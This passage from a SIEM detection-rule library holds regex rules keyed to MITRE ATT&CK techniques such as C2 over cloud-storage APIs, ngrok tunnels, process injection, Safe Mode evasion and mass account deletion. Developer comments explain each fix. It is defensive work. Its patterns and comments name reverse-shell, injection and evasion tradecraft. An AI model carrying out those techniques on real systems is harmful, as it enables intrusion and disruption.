    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "medium",
    outputCategory: "Discovery",
    alertTitle: "Password Policy Discovery for Attack Tuning",
    mitreTactics: ["TA0007"],
    mitreTechniqueIds: ["T1201"],
  },

  // ── MITRE ATT&CK - Collection Extended (TA0009) ───────────────────────────
  {
    name: "Audio Capture via Microphone",
    description: "Detects unauthorized access to microphone for covert audio recording.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(microphone.*access.*unauth|audio.*capture.*covert|waveInOpen.*spy.*record|audio.*record.*spyware|microphone.*corp.*device.*unauth)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Collection",
    alertTitle: "Unauthorized Microphone Audio Capture",
    mitreTactics: ["TA0009"],
    mitreTechniqueIds: ["T1123"],
  },
  {
    name: "Video Capture via Camera",
    description: "Detects unauthorized webcam access for covert video surveillance.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(webcam.*unauth.*access|camera.*covert.*record|video.*capture.*spy|DirectShow.*webcam.*covert|camera.*device.*corp.*unauth.*spy)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Collection",
    alertTitle: "Unauthorized Webcam Video Capture Detected",
    mitreTactics: ["TA0009"],
    mitreTechniqueIds: ["T1125"],
  },
  {
    name: "SharePoint/Confluence Data Mining",
    description: "Detects systematic bulk access to SharePoint or Confluence document repositories.",
    ruleType: "threshold",
    conditions: [
      // Two defects, both fatal. The pattern waited for prose ("bulk access docs")
      // that Office 365 audit never emits; the real event is
      // FileSyncDownloadedFull carrying ItemCount. And the distinct-count keyed on
      // `document_id`, a field no parser and no vendor sets, so the unique set
      // stayed empty and the threshold could never be reached however many
      // documents were taken. The bulk marker is now IN the pattern — an ItemCount
      // in the hundreds, or "1240 files downloaded" — which makes one event the
      // finding, so the rule no longer depends on a count it cannot take.
      //
      // The first attempt at that count was itself too loose — "a 3-digit number,
      // then a word like file, then a word like sync" also describes a Postgres
      // checkpoint line and an auditd PATH record, and the false-positive bench
      // caught all three (including this rule's own decoy) before it shipped. The
      // count is now BOUND to the noun it counts: "1240 files", not a number
      // somewhere upstream of the word "file".
      { field: "message", operator: "regex", value: "(?i)((FileSyncDownloadedFull|FileDownloaded|GetObject|BlobDownload)[^\\n]{0,300}(ItemCount|object_count|file_count)[^\\n]{0,10}\\b\\d{3,}\\b|\\b\\d{3,}\\s{0,3}(files?|objects?|items?|documents?|records?)\\b[^\\n]{0,40}(download|sync|export|copied|retriev)|(download|export|sync)\\w{0,4}\\s{0,3}\\b\\d{3,}\\s{0,3}(files?|objects?|items?|documents?)\\b|(S3|GCS|SharePoint|Confluence|Azure[^\\n]{0,10}Blob|cloud[^\\n]{0,10}storage|object[^\\n]{0,10}storage)[^\\n]{0,40}(bulk|mass)[^\\n]{0,20}(download|export))" },
    ],
    ruleLogic: { threshold: 1, groupBy: "user" },
    timeWindowMinutes: 30,
    outputSeverity: "high",
    outputCategory: "Collection",
    alertTitle: "SharePoint/Confluence Bulk Document Data Mining",
    mitreTactics: ["TA0009"],
    mitreTechniqueIds: ["T1213.002"],
  },
  {
    name: "Mailbox Collection via Bulk Message Access",
    description: "Detects reading of email threads without user consent for intelligence collection.",
    ruleType: "pattern_match",
    conditions: [
      // RENAMED, because the old name described a technique the rule never
      // detected. Thread hijacking is 'Email Thread Hijacking Attack' next door
      // -- a reply chain with a payload injected into it -- and that rule is
      // PROVEN. What this one's threshold actually models is COLLECTION: one
      // actor reading many distinct messages, counted per user with uniqueField
      // email_id. So it now reads the records that say a message was read.
      // MailItemsAccessed is the Unified Audit Log operation for exactly that,
      // EWS writes GetItem and SyncFolderItems, and Graph writes the /messages
      // path.
      { field: "message", operator: "regex", value: "(?i)(\\bMailItemsAccessed\\b|Operation[\"'\\s:=]{1,4}\"?MailItemsAccessed|(?:EWS|Exchange[\\s_-]?Web[\\s_-]?Services)[^\\n]{0,60}(?:GetItem|SyncFolderItems|FindItem)\\b|\\b(?:GetItem|SyncFolderItems)\\b[^\\n]{0,60}(?:mailbox|impersonat|Delegate)|graph\\.microsoft\\.com[^\\n]{0,70}/(?:me|users/[^/\\s]{1,60})/(?:messages|mailFolders)|\\bMailboxLogin\\b[^\\n]{0,60}(?:Delegate|Admin))" },
      // The discriminator, and the rule is wrong without it. MailItemsAccessed
      // fires when anyone reads a message INCLUDING the mailbox owner, so a
      // threshold of ten distinct messages per user would alert on everybody
      // who read their inbox this morning. The audit record carries LogonType:
      // 0 is the owner, 1 is an admin, 2 is a delegate. Only the last two are a
      // finding, and EWS impersonation is the same fact under another name.
      { field: "message", operator: "regex", value: "(?i)(\"?Logon[\\s_-]?Type\"?[\\s:=']{1,4}\"?[12]\\b|\\bDelegate\\b|\\bExchangeImpersonation\\b|\\bimpersonat)" },
    ],
    ruleLogic: { threshold: 10, groupBy: "user", uniqueField: "email_id" },
    timeWindowMinutes: 30,
    outputSeverity: "high",
    outputCategory: "Collection",
    alertTitle: "Email Thread Covert Intelligence Collection",
    mitreTactics: ["TA0009"],
    mitreTechniqueIds: ["T1114.001"],
  },

  // ── MITRE ATT&CK - Command and Control Extended (TA0011) ──────────────────
  {
    name: "Protocol Tunneling via HTTP/2",
    description: "Detects C2 communication tunneled through HTTP/2 multiplexed streams.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(HTTP2.*tunnel.*C2|HTTP\\/2.*multiplexed.*C2|h2.*protocol.*tunnel.*malware|HTTP2.*covert.*channel|HTTP\\/2.*stream.*C2.*detect)" },
    ],
    ruleLogic: { threshold: 3, groupBy: "src_ip" },
    timeWindowMinutes: 10,
    outputSeverity: "high",
    outputCategory: "Command and Control",
    alertTitle: "C2 Communication Tunneled via HTTP/2",
    mitreTactics: ["TA0011"],
    mitreTechniqueIds: ["T1572"],
  },
  {
    name: "C2 over a Cloud Storage or File-Sync API",
    description: "Detects malware using cloud storage APIs as covert C2 channels.",
    ruleType: "pattern_match",
    conditions: [
      // Renamed and extended, and it absorbs "C2 via Cloud Storage
      // (S3/Blob/GCS)" and "C2 via Microsoft Graph API". Those two were prose
      // chains asking a log line to say the words command and control; this
      // rule was already PROVEN and already carried the shape that works. The
      // shape is the whole idea and it is worth stating plainly: the carrier is
      // a service the organisation genuinely uses, so the hostname alone proves
      // nothing -- what betrays a dead drop is WHO is talking to it. A browser
      // sends a browser user-agent. python-requests, curl, Go-http-client,
      // WinHttp and a bare PowerShell web client do not, and none of them has
      // any business holding a Bearer token against a file-sync API. S3, Azure
      // Blob and Google Cloud Storage join the carrier list on those terms, as
      // does the Graph drive endpoint that the retired Graph rule was reaching
      // for. Adding a carrier is now a token rather than a rule. The bucket
      // hostnames are matched from the service suffix rather than the full
      // name-plus-suffix, which fits the shape gate's cap and loses nothing:
      // the suffix is the part that identifies the service, and the bucket name
      // in front of it is different for every customer anyway.
      { field: "message", operator: "regex", value: "(?i)((content\\.dropboxapi\\.com|api\\.dropboxapi\\.com|api\\.onedrive\\.com|graph\\.microsoft\\.com[^\\n]{0,30}/drive|www\\.googleapis\\.com[^\\n]{0,20}/(drive|storage)|api\\.box\\.com|\\.s3[.-][a-z0-9-]{1,20}\\.amazonaws\\.com|\\.blob\\.core\\.windows\\.net|storage\\.googleapis\\.com)[^\\n]{0,200}(python-requests|curl/|Go-http-client|\\bpowershell|\\bWinHttp|\\blibcurl|\\bokhttp|Bearer\\s)|(\\bOneDrive|\\bDropbox|Google[ _-]?Drive|\\bBox|\\bS3\\b|blob[\\s_-]?storage)[^\\n]{0,40}(\\bC2|\\bbeacon|dead[\\s_-]?drop|command[ _-]?channel))" },
    ],
        // `groupBy: "process_name"` resolved to "" on all three records this rule
    // matches, and always will: the evidence is a PROXY log, and a proxy sees a
    // client address and a URL — never a process. Every beacon in the estate
    // shared one bucket. The client address is on every one of those records
    // and is also what a Sysmon network-connect carries, so it is the pivot
    // both halves of the evidence can populate.
    ruleLogic: { threshold: 3, groupBy: "sourceIp" },
    timeWindowMinutes: 30,
    outputSeverity: "high",
    outputCategory: "Command and Control",
    alertTitle: "C2 Communication via Cloud Storage API",
    mitreTactics: ["TA0011"],
    mitreTechniqueIds: ["T1102.002"],
  },
  {
    name: "Ngrok Tunnel Used for C2 or Exfiltration",
    description: "Detects ngrok or similar reverse proxy tunnels used to expose internal services or exfiltrate data.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(ngrok.*tunnel.*corp.*network|ngrok.*io.*connection.*corporate|localtunnel.*expose.*internal|pagekite.*tunnel.*C2|serveo.*reverse.*proxy.*corp|\\\\ngrok\\.exe\\b[^\\n]{0,300}cmd=|cmd=ngrok (?:tcp|http|tls|start) |cmd=ngrok\\.exe (?:tcp|http|tls|start) )" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Command and Control",
    alertTitle: "Ngrok/Reverse Proxy Tunnel Detected on Corporate Network",
    mitreTactics: ["TA0011"],
    mitreTechniqueIds: ["T1572"],
  },
  {
    name: "Fallback Channel - Secondary C2 Activated",
    description: "Detects activation of fallback C2 channels when primary is blocked.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(C2.*fallback.*channel.*activate|secondary.*C2.*beacon.*start|backup.*C2.*connection.*detect|alternate.*C2.*channel.*switch|C2.*failover.*detect)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Command and Control",
    alertTitle: "Fallback C2 Channel Activated",
    mitreTactics: ["TA0011"],
    mitreTechniqueIds: ["T1008"],
  },

  // ── MITRE ATT&CK - Exfiltration Extended (TA0010) ────────────────────────
  {
    name: "Data Exfiltration via Removable Media Encryption",
    description: "Detects data being encrypted then copied to removable media for exfiltration.",
    ruleType: "sequence",
    conditions: [
      // Rewritten on real evidence, as two conditions. Copying files to a USB stick is
      // ordinary; ENCRYPTING them on the way is what turns it into exfiltration that
      // the DLP inspecting the drive cannot read. So the archiver-with-a-password is
      // condition one and the removable destination is condition two, and neither
      // alone raises anything.
      { field: "message", operator: "regex", value: "(?i)((\\brar\\b|\\b7z[agr]?\\b|\\bzip\\b|Compress-Archive|veracrypt|truecrypt|bitlocker[\\s_-]?to[\\s_-]?go)[^\\n]{0,80}(-hp\\S{0,30}|-p\\S{4,30}|--password|encrypt)|encrypted[\\s_-]?(archive|container|volume)[^\\n]{0,60}(creat|writ|copi))" },
      { field: "message", operator: "regex", value: "(?i)(removable|\\bUSB\\b|mass[\\s_-]?storage|external[\\s_-]?(drive|disk)|\\/media\\/|\\/mnt\\/usb|\\b[E-H]:\\\\)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 30,
    outputSeverity: "critical",
    outputCategory: "Exfiltration",
    alertTitle: "Encrypted Data Exfiltration via Removable Media",
    mitreTactics: ["TA0010"],
    mitreTechniqueIds: ["T1052.001"],
  },
  {
    name: "Scheduled Transfer - Timed Data Exfiltration",
    description: "Detects scheduled exfiltration tasks that transfer data at set times to avoid detection.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(scheduled.*task.*data.*transfer.*external|cron.*job.*upload.*external.*periodic|timed.*exfil.*detect|scheduled.*transfer.*corporate.*data|periodic.*upload.*external.*data)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 60,
    outputSeverity: "high",
    outputCategory: "Exfiltration",
    alertTitle: "Scheduled Data Exfiltration Transfer Detected",
    mitreTactics: ["TA0010"],
    mitreTechniqueIds: ["T1029"],
  },
  {
    name: "Exfiltration via Physical Medium - Printer",
    description: "Detects use of network printers to exfiltrate data by printing sensitive documents.",
    ruleType: "threshold",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(sensitive.*document.*print.*physical.*exfil|mass.*print.*sensitive.*physical|printer.*used.*data.*exfil|network.*print.*sensitive.*classify|print.*job.*physical.*exfil)" },
    ],
    ruleLogic: { threshold: 5, groupBy: "user" },
    timeWindowMinutes: 30,
    outputSeverity: "medium",
    outputCategory: "Exfiltration",
    alertTitle: "Physical Medium Exfiltration via Printer",
    mitreTactics: ["TA0010"],
    mitreTechniqueIds: ["T1011.001"],
  },

  // ── MITRE ATT&CK - Impact Extended (TA0040) ──────────────────────────────
  {
    name: "System Shutdown Initiated Remotely",
    description: "Detects remote system shutdown commands used for disruption.",
    ruleType: "threshold",
    conditions: [
      // Rewritten on real evidence. Windows writes 1074 with the process and the user
      // that asked, and a REMOTE request names the initiating host with a UNC prefix.
      // The command-line forms are the same act seen a moment earlier -- shutdown
      // /m, Restart-Computer -ComputerName -- and both are ordinary admin tools,
      // which is exactly why the remote qualifier has to be there.
      { field: "message", operator: "regex", value: "(?i)((^|\\D)1074\\D[^\\n]{0,200}(remote|\\\\\\\\[A-Za-z0-9_-]{2,})|shutdown(\\.exe)?[^\\n]{0,60}[\\/-]m\\s{0,2}\\\\\\\\|(Restart|Stop)-Computer[^\\n]{0,60}-ComputerName|(shutdown|reboot|restart)[^\\n]{0,50}(initiat|request)\\w{0,3}[^\\n]{0,50}(remote|by[^\\n]{0,20}\\\\\\\\)|wmic[^\\n]{0,60}\\bos\\b[^\\n]{0,30}(shutdown|reboot))" },
    ],
    // `groupBy: "src_ip"` resolved to "" on all three matching records. A
    // Windows 1074 names the process, the COMPUTER and the account that asked
    // for the shutdown — never an address — and `Restart-Computer -ComputerName`
    // is a command line. Every shutdown in the estate therefore shared one
    // bucket, and the rule's own alert title says MASS, which needs a subject.
    //
    // The two facts the records do carry are the actor and the machine, so this
    // counts the way `Ransomware Network Propagation` counts: one account,
    // three or more DIFFERENT computers, inside five minutes. Rebooting one
    // server three times is patching; rebooting three servers is the claim.
    ruleLogic: { threshold: 3, groupBy: "user", uniqueField: "hostname" },
    timeWindowMinutes: 5,
    outputSeverity: "critical",
    outputCategory: "Impact",
    alertTitle: "Mass Remote System Shutdown - Destructive Attack",
    mitreTactics: ["TA0040"],
    mitreTechniqueIds: ["T1529"],
  },
  {
    name: "Firmware Destruction Attack",
    description: "Detects attempts to destroy firmware on network devices or endpoints.",
    ruleType: "pattern_match",
    conditions: [
      // Was `firmware.*destroy.*attack`. Firmware is destroyed with specific
      // tools — flashrom -w, afuwin, fptw64, chipsec — or through a BMC/iDRAC/iLO
      // flash, or by clearing the EFI variable store. A firmware UPDATE completing
      // stays quiet.
      { field: "message", operator: "regex", value: "(?i)(\\bflashrom\\b[^\\n]{0,40}-w\\b|\\bafuwin|\\bfptw?64|\\bchipsec\\b[^\\n]{0,40}(write|overwrit)|(BIOS|UEFI|firmware)[^\\n]{0,40}(erase|wipe|overwrit|corrupt|brick)|(BMC|iDRAC|iLO|IPMI)[^\\n]{0,40}firmware[^\\n]{0,30}(write|flash|downgrade)[^\\n]{0,30}(unauthori[sz]|unsigned)|EFI[^\\n]{0,20}variable[^\\n]{0,30}(delet|wipe|clear))" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "critical",
    outputCategory: "Impact",
    alertTitle: "Firmware Destruction Attack Detected",
    mitreTactics: ["TA0040"],
    mitreTechniqueIds: ["T1495"],
  },
  {
    name: "Service Account Removal - Identity Disruption",
    description: "Detects bulk removal of service accounts causing application disruption.",
    ruleType: "threshold",
    conditions: [
      { field: "message",       // Was `service.*account.*delete.*bulk` / `Remove-ADUser.*service.*mass` /
      // `service.*account.*remove.*disruption` — no directory, cloud IAM or Linux
      // log contains the words "bulk", "mass" or "disruption". The rule described
      // the analyst's conclusion, so it matched nothing.
      //
      // Worse, the evidence it should have used was covered NOWHERE in the
      // library: a keyword sweep found ZERO rules mentioning Windows event 4726
      // ("A user account was deleted"), the primary signal for T1531. 4720
      // (created), 4728 (group added) and 4740 (locked out) were all covered;
      // deletion was not. Deleting an account is how an intruder removes the
      // account they burned, and how a disgruntled insider disrupts a business.
      //
      // Found by the coverage probe: a benign offboarding template reached zero
      // rules, which sent me looking for the rule that should have seen it.
      // Bulk-ness stays in the THRESHOLD, where it belongs — a single deletion is
      // ordinary offboarding.
operator: "regex", value: "(?i)((?:^|Event\\s?ID\\D{0,4})(4726|4743)\\b|Remove-ADUser|Remove-ADServiceAccount|Remove-LocalUser|\\buserdel\\b|\\bdeluser\\b|DeleteUser\\b|DeleteServiceAccount\\b|Delete\\s+user\\b|account was deleted)" },
    ],
    ruleLogic: { threshold: 3, groupBy: "admin_user" },
    timeWindowMinutes: 10,
    outputSeverity: "critical",
    outputCategory: "Impact",
    alertTitle: "Bulk Service Account Deletion - Identity Disruption",
    mitreTactics: ["TA0040"],
    mitreTechniqueIds: ["T1531"],
  },

  // ── Sub-technique Deep Dive - T1059 Script Interpreters ──────────────────
  {
    name: "Lua Script Malicious Execution",
    description: "Detects malicious Lua script execution via embedded interpreters in legitimate software.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(lua.*script.*malicious.*exec|lua.*interpreter.*payload|nmap.*script.*engine.*malicious|Lua.*C2.*payload|lua.*exec.*suspicious)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "medium",
    outputCategory: "Execution",
    alertTitle: "Malicious Lua Script Execution Detected",
    mitreTactics: ["TA0002"],
    mitreTechniqueIds: ["T1059"],
  },
  {
    name: "Ruby Script Malicious Execution",
    description: "Detects malicious Ruby scripts used for attack tooling execution.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(ruby.*malicious.*exec|ruby.*-e.*exec.*suspicious|ruby.*script.*attack.*tool|Metasploit.*ruby.*exec|ruby.*payload.*exec|cmd=ruby [^\\n]{0,60}-e [^\\n]{0,300}(?:TCPSocket|IO\\.popen|/bin/sh))" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "medium",
    outputCategory: "Execution",
    alertTitle: "Malicious Ruby Script Execution",
    mitreTactics: ["TA0002"],
    mitreTechniqueIds: ["T1059"],
  },
  {
    name: "Go Binary Reverse Shell",
    description: "Detects Go-compiled reverse shells used for C2 - often statically compiled to evade AV.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(golang.*reverse.*shell|Go.*binary.*reverse.*shell|go.*compile.*shell.*payload|golang.*static.*binary.*C2|go.*compiled.*reverse.*shell)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Execution",
    alertTitle: "Go-Compiled Reverse Shell Detected",
    mitreTactics: ["TA0002"],
    mitreTechniqueIds: ["T1059"],
  },
  {
    name: "AutoHotKey Script Malicious Execution",
    description: "AutoHotkey ran from a user-writable directory, or ran a script kept in one. AutoHotkey is a legitimate automation tool that malware loaders ship alongside their own .ahk script (it is signed, so it passes application allow-lists). Installed copies run from Program Files; one unpacked into Temp, Downloads, AppData, Public or ProgramData was dropped there.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(\\\\(?:Temp|Downloads|AppData|Public|ProgramData)\\\\[^\\n\\\"]{0,160}autohotkey(?:u?(?:32|64))?\\.exe|autohotkey(?:u?(?:32|64))?\\.exe\\\"?\\s[^\\n]{0,200}\\\\(?:Temp|Downloads|AppData|Public|ProgramData)\\\\[^\\n\\\"]{0,160}\\.ahk)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "medium",
    outputCategory: "Collection",
    alertTitle: "AutoHotKey Malicious Script - Possible Keylogger",
    mitreTactics: ["TA0009"],
    mitreTechniqueIds: ["T1056.001"],
  },
  {
    name: "AWK/SED Command Injection on Linux",
    description: "Detects AWK or SED used for command injection attacks on Linux systems.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(awk.*system.*cmd.*inject|sed.*-e.*exec.*inject|awk.*exec.*shell.*inject|awk.*BEGIN.*system.*malicious|sed.*script.*command.*injection|cmd=[gm]?awk [^\\n]{0,80}BEGIN[^\\n]{0,20}system\\()" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "medium",
    outputCategory: "Execution",
    alertTitle: "AWK/SED Command Injection Attack",
    mitreTactics: ["TA0002"],
    mitreTechniqueIds: ["T1059.004"],
  },

  // ── Sub-technique Deep Dive - T1547 Boot/Logon Autostart ─────────────────
  {
    name: "Kernel Modules Autostart via /etc/modules",
    description: "Detects modification of /etc/modules or modprobe.d for kernel module autoloading.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(/etc/modules[^\\n]{0,100}modify[^\\n]{0,100}unauth|/etc/modprobe\\.d[^\\n]{0,100}new[^\\n]{0,100}file|modprobe[^\\n]{0,100}conf[^\\n]{0,100}malicious[^\\n]{0,100}add|kernel[^\\n]{0,100}module[^\\n]{0,100}autoload[^\\n]{0,100}persist|modules-load\\.d[^\\n]{0,100}new[^\\n]{0,100}entry|type=PATH[^\\n]{0,80}name=\\\"?/etc/(?:modules|modules-load\\.d/[^\\s\\\"]{1,120}|modprobe\\.d/[^\\s\\\"]{1,120})\\\"?[^\\n]{0,200}nametype=CREATE)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Persistence",
    alertTitle: "Kernel Module Autoload Persistence via /etc/modules",
    mitreTactics: ["TA0003"],
    mitreTechniqueIds: ["T1547.006"],
  },
  {
    name: "Active Setup Registry Persistence",
    description: "Detects use of Active Setup registry keys for user-level persistence.",
    ruleType: "pattern_match",
    conditions: [
      // The registry path IS the persistence. Sysmon writes the key and the value;
      // it does not write "Active Setup registry backdoor", which is what four of
      // the five branches were waiting for. Active Setup runs its StubPath once
      // per user at logon and is one of the quietest footholds on Windows.
      { field: "message", operator: "regex", value: "(?i)(Active[\\s_]?Setup[^\\n]{0,60}Installed[\\s_]?Components[^\\n]{0,120}(\\bStubPath|\\{[0-9A-Fa-f-]{36}\\})|StubPath[^\\n]{0,120}(\\.exe|\\.dll|\\.bat|\\.ps1|\\.vbs|\\bcmd|\\bpowershell)|Active[\\s_]?Setup[^\\n]{0,40}(\\bpersist|\\bbackdoor))" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Persistence",
    alertTitle: "Active Setup Registry Persistence Mechanism",
    mitreTactics: ["TA0003"],
    mitreTechniqueIds: ["T1547.014"],
  },

  // ── Sub-technique Deep Dive - T1055 Process Injection ────────────────────
  {
    name: "Virtualalloc/WriteProcessMemory Injection",
    description: "Detects classic shellcode injection via VirtualAllocEx and WriteProcessMemory API calls.",
    ruleType: "pattern_match",
    conditions: [
      // Rewritten on real evidence. The rule is NAMED for two API calls and did not read
      // either of them. Classic remote injection is a sequence -- allocate in the
      // target, write the payload, start a thread on it -- and EDR telemetry records
      // those call names. The unbacked-RX branch is the same fact seen from the other
      // end: executable memory with no file behind it is what the sequence produces.
      { field: "message", operator: "regex", value: "(?i)((VirtualAllocEx|NtAllocateVirtualMemory)[^\\n]{0,90}(WriteProcessMemory|NtWriteVirtualMemory)|(WriteProcessMemory|NtWriteVirtualMemory)[^\\n]{0,90}(CreateRemoteThread|NtCreateThreadEx|RtlCreateUserThread|QueueUserAPC)|VirtualProtectEx[^\\n]{0,70}PAGE_EXECUTE_READ?WRITE|(PAGE_EXECUTE_READWRITE|\\bRWX\\b)[^\\n]{0,60}(remote|cross-?process|unbacked)|unbacked[^\\n]{0,30}(executable|\\bRX\\b)[^\\n]{0,30}(memory|region))" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "critical",
    outputCategory: "Defense Evasion",
    alertTitle: "Classic Shellcode Injection via VirtualAllocEx",
    mitreTactics: ["TA0005"],
    mitreTechniqueIds: ["T1055.001"],
  },
  {
    name: "Thread Hijacking Code Injection",
    description: "Detects thread context manipulation for code injection (SuspendThread, SetThreadContext).",
    ruleType: "pattern_match",
    conditions: [
      // One branch qualified after it fired on a phishing email. The bare
      // phrase `thread hijack` was written for THREAD-EXECUTION hijacking --
      // suspend a thread, rewrite its context, resume it into shellcode -- but
      // EMAIL thread hijacking is an entirely different technique with the same
      // two words in it, and QakBot's whole delivery method is called that. A
      // critical code-injection alert raised by a reply-chain phishing campaign
      // is the kind of noise that teaches an analyst to skim the queue. The
      // phrase now needs an injection word beside it. The API-pair branches are
      // untouched and are what make this rule PROVEN: SuspendThread followed by
      // SetThreadContext is not ambiguous about anything.
      { field: "message", operator: "regex", value: "(?i)((SuspendThread|NtSuspendThread)[^\\n]{0,90}(SetThreadContext|NtSetContextThread)|(SetThreadContext|NtSetContextThread)[^\\n]{0,90}(ResumeThread|NtResumeThread)|thread[\\s_-]?(execution[\\s_-]?)?hijack\\w{0,4}[^\\n]{0,44}(process|inject|shellcode|memory|context|payload)|GetThreadContext[^\\n]{0,60}SetThreadContext)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "critical",
    outputCategory: "Defense Evasion",
    alertTitle: "Thread Context Hijacking Code Injection",
    mitreTactics: ["TA0005"],
    mitreTechniqueIds: ["T1055.003"],
  },
  {
    name: "Extra Window Memory Injection",
    description: "Detects Extra Window Memory (EWM) injection technique for code injection.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(SetWindowLong.*EWM.*inject|Extra.*Window.*Memory.*inject|EWM.*code.*inject.*detect|SetWindowLongPtr.*malicious.*inject|window.*memory.*inject.*EWM)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Defense Evasion",
    alertTitle: "Extra Window Memory (EWM) Code Injection",
    mitreTactics: ["TA0005"],
    mitreTechniqueIds: ["T1055.011"],
  },

  // ── Sub-technique Deep Dive - T1562 Impair Defenses ──────────────────────
  {
    name: "Disable or Modify System Firewall",
    description: "Detects disabling or weakening of host-based firewall rules.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(netsh.*firewall.*disable|netsh.*advfirewall.*off|iptables.*flush.*disable|ufw.*disable|firewall.*turn.*off.*endpoint)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Defense Evasion",
    alertTitle: "Host-Based Firewall Disabled",
    mitreTactics: ["TA0005"],
    mitreTechniqueIds: ["T1562.004"],
  },
  {
    name: "Safe Mode Boot for AV Evasion",
    description: "Detects rebooting into Safe Mode to bypass security software for ransomware delivery.",
    ruleType: "pattern_match",
    conditions: [
      // THE ONE VARIANT THIS READ IS THE ONE THE CREWS DO NOT USE. `bcdedit.*safeboot
      // .*minimal` was the only branch tied to a real command; the other four waited
      // for the log to name the ransomware family or to call the reboot an AV bypass,
      // which no boot loader does. And `safeboot minimal` starts Windows with no
      // networking — useless to a crew that still needs the file shares it came for.
      // Measured on the real command:
      //
      //   Process Create: CommandLine: bcdedit /set {default} safeboot network
      //     → read by `Windows Boot Configuration Modified`, a generic HIGH, and NOT
      //       by this rule, which is the critical named for the technique.
      //
      // Both variants are read now, plus `safebootalternateshell`, which is how the
      // payload gets itself launched once Safe Mode is up, and the GUI and WMI routes
      // to the same setting. `bcdedit /enum` stays quiet: reading the boot store is
      // not changing it, and the generic rule already proves that case.
      { field: "message", operator: "regex", value: "(?i)(bcdedit[^\\n]{0,60}safeboot(?![a-z])|bcdedit[^\\n]{0,60}safebootalternateshell|\\bsafeboot\\s*(?:=|\\s)\\s*(network|minimal|dsrepair)|msconfig[^\\n]{0,40}(safe[\\s_-]?boot|bootsafe)|Win32_?(?:ComputerSystem|OperatingSystem)[^\\n]{0,60}safe[\\s_-]?mode|(?:reboot|restart)[^\\n]{0,30}safe[\\s_-]?mode[^\\n]{0,30}(?:bypass|evade|disable[^\\n]{0,10}(?:AV|defender|antivirus)))" },
      { field: "message", operator: "not_regex", value: "(?i)(bcdedit[^\\n]{0,20}/enum|\\bdeletevalue[^\\n]{0,20}safeboot|safeboot[^\\n]{0,30}(remov|delet|clear)|recovery[\\s_-]?environment[\\s_-]?repair)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "critical",
    outputCategory: "Defense Evasion",
    alertTitle: "Safe Mode Boot Configured for AV Bypass",
    mitreTactics: ["TA0005"],
    mitreTechniqueIds: ["T1562.009"],
  },
  {
    name: "Downgrade Attack - PowerShell Version 2",
    description: "Detects PowerShell downgrade to version 2 to bypass Script Block Logging.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(engineVersion[\\s:=]{1,3}2\\.0\\b|powershell[^\\n]{0,100}-version[^\\n]{0,100}2|powershell[^\\n]{0,100}downgrade[^\\n]{0,100}version[^\\n]{0,100}2|PS[^\\n]{0,100}v2[^\\n]{0,100}bypass[^\\n]{0,100}logging|PowerShell[^\\n]{0,100}2\\.0[^\\n]{0,100}scriptblock[^\\n]{0,100}bypass|powershell[^\\n]{0,100}-v[^\\n]{0,100}2[^\\n]{0,100}bypass)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Defense Evasion",
    alertTitle: "PowerShell Version 2 Downgrade Attack",
    mitreTactics: ["TA0005"],
    mitreTechniqueIds: ["T1562.010"],
  },

  // ── Sub-technique Deep Dive - T1078 Valid Accounts ────────────────────────
  {
    name: "Local Account Used for Remote Lateral Movement",
